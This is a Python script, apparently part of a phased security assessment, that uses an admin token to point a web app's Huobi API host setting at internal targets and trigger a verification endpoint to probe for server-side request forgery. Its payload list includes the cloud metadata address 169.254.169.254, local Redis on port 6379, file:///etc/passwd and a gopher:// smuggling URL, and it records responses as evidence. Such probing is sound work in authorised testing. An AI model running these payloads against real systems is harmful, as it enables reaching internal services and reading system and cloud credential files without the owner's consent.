#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase16b: admin settings huobi_api_host -> server-side request probe via POST /api/recharge/admin/verify-huobi."""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
out = []
def call(tag, method, path, body=None, token=T, timeout=45, gap=0.9):
    r = send(method, path, token=token, json_body=body, proxy=P, timeout=timeout)
    j = jbody(r, 800)
    rec = {"tag": tag, "method": method, "path": path, "req": body, "status": r.get("status"), "ms": r.get("ms"), "body": j}
    out.append(rec)
    print(tag, r.get("status"), r.get("ms"), json.dumps(j, ensure_ascii=False)[:300], flush=True)
    if gap: time.sleep(gap)
    return r, j

def sets(k, v, tag=None):
    return call(tag or ("set_" + k), "POST", "/api/settings", {"key": k, "value": v}, gap=0.5)

# baseline with no keys
call("verify_huobi_baseline_nokeys", "POST", "/api/recharge/admin/verify-huobi")

# fake keys so the request goes out
sets("huobi_api_key", "q7k2fakekey0000000000")
sets("huobi_secret_key", "q7k2fakesecret0000000000000000")

hosts = [
    ("empty", ""),
    ("local_1", "http://127.0.0.1:1"),
    ("local_80", "http://127.0.0.1:80"),
    ("local_3000", "http://127.0.0.1:3000"),
    ("local_6379", "http://127.0.0.1:6379"),
    ("meta", "http://169.254.169.254"),
    ("example", "http://example.com"),
    ("file", "file:///etc/passwd"),
    ("gopher", "gopher://127.0.0.1:6379/_PING"),
]
for name, h in hosts:
    sets("huobi_api_host", h, "sethost_" + name)
    call("verify_huobi_" + name, "POST", "/api/recharge/admin/verify-huobi", timeout=50, gap=1.2)

# restore
sets("huobi_api_host", "")
sets("huobi_api_key", "")
sets("huobi_secret_key", "")
call("settings_after_restore", "GET", "/api/settings")

json.dump(out, open(os.path.join(HERE, "evidence", "p16_huobi_ssrf.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
